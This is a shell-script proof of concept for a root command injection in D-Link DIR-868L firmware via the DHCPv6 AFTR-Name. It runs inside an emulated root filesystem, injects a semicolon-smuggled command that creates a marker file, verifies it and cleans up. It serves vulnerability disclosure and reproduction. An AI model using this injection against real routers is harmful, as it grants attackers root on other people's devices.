#!/bin/sh
# CVE-TBD (D-Link DIR-868L 2.05B02, DHCPv6 AFTR-Name -> root command injection)
# Non-destructive reproduction inside a REHOSTED root filesystem.
#
# usage: R=/path/to/rehost/rootfs sh poc_rehost.sh
#
# Requirements:
# - the firmware root filesystem extracted and rehosted so that the ARM
# binaries run (chroot + QEMU user-mode / arm-binfmt-P);
# - the device's xmldb daemon running inside the chroot
# (/usr/sbin/xmldb), otherwise xmldbc returns 255.
#
# The PoC only creates an empty marker file under /tmp. It does not change
# configuration, flash firmware, or install persistence.

set -u
R="${R:?set R to the rehost rootfs}"

# Inside the chroot, /tmp is a symlink to /var/tmp, so the marker is looked up
# at $R/var/tmp/... from the host side.
MARK_NAME=DSLITE_PWNED
MARK_HOST="$R/var/tmp/$MARK_NAME"
MARK_DEV="/var/tmp/$MARK_NAME"

echo "=== 0. tidy up ==="
rm -f "$MARK_HOST"

echo "=== 1. make sure the console does not block ==="
# The rehost may bind the host /dev into the chroot, which makes
# /dev/console a real terminal; writes to it can block. Point it at a file.
if mountpoint -q "$R/dev/console" 2>/dev/null; then
 umount "$R/dev/console" 2>/dev/null || true
fi
: > "$R/var/tmp/fakeconsole"
mount --bind "$R/var/tmp/fakeconsole" "$R/dev/console" 2>/dev/null \
 && echo " /dev/console bound to a regular file" \
 || echo " (bind failed; continuing)"

echo "=== 2. build a minimal runtime tree ==="
chroot "$R" /usr/sbin/xmldbc -s /runtime/inf:1/uid WAN-2 >/dev/null 2>&1
chroot "$R" /usr/sbin/xmldbc -s /runtime/inf:1/inet/ipv4/ipaddr 192.0.2.2 >/dev/null 2>&1
chroot "$R" /usr/sbin/xmldbc -s /runtime/inf:1/inet/ipv4/ipv4in6/mode dslite >/dev/null 2>&1

echo "=== 3. deliver the attacker-controlled AFTR name ==="
# On real hardware this value arrives in DHCPv6 option 64 from the upstream
# server. Here we reproduce the value that the firmware's own consumer
# (inet6_dhcpc_helper.php) would store.
PAYLOAD='2001:db8::1;touch /var/tmp/'"$MARK_NAME"';echo'
chroot "$R" /usr/sbin/xmldbc -s /runtime/inf:1/inet/ipv4/ipv4in6/remote "$PAYLOAD" >/dev/null 2>&1
printf ' stored value: '
chroot "$R" /usr/sbin/xmldbc -g /runtime/inf:1/inet/ipv4/ipv4in6/remote
echo

echo "=== 4. trigger the DS-Lite start path (same call as inet_ipv4.php) ==="
chroot "$R" /usr/sbin/phpsh debug /etc/scripts/IPV4.DSLITE.php ACTION=DSLITE_START \
 INF=WAN-2 IFNAME=ip6tnl0 INET=INET.WAN-2 \
 INETP=/runtime/inf:1/inet INFPREV=WAN-1 >/dev/null 2>&1

echo " generated statement:"
grep -a "tunnel add" "$R/var/tmp/fakeconsole" 2>/dev/null | head -1 | sed 's/^/ /'
echo

echo "=== 5. result ==="
if [ -f "$MARK_HOST" ]; then
 echo " MARKER CREATED -> command executed as root"
 ls -l "$MARK_HOST"
 RC=0
else
 echo " marker NOT created (check that xmldb is running inside the chroot)"
 RC=1
fi

echo
echo "=== 6. cleanup ==="
rm -f "$MARK_HOST"
chroot "$R" /usr/sbin/xmldbc -X /runtime/inf:1/inet/ipv4/ipv4in6/remote >/dev/null 2>&1
chroot "$R" /usr/sbin/xmldbc -X /runtime/inf:1/inet/ipv4/ipaddr >/dev/null 2>&1
chroot "$R" /usr/sbin/xmldbc -X /runtime/inf:1/inet/ipv4/ipv4in6/mode >/dev/null 2>&1
rm -f "$R/var/tmp/fakeconsole"
umount "$R/dev/console" 2>/dev/null || true
echo " done"

exit "$RC"
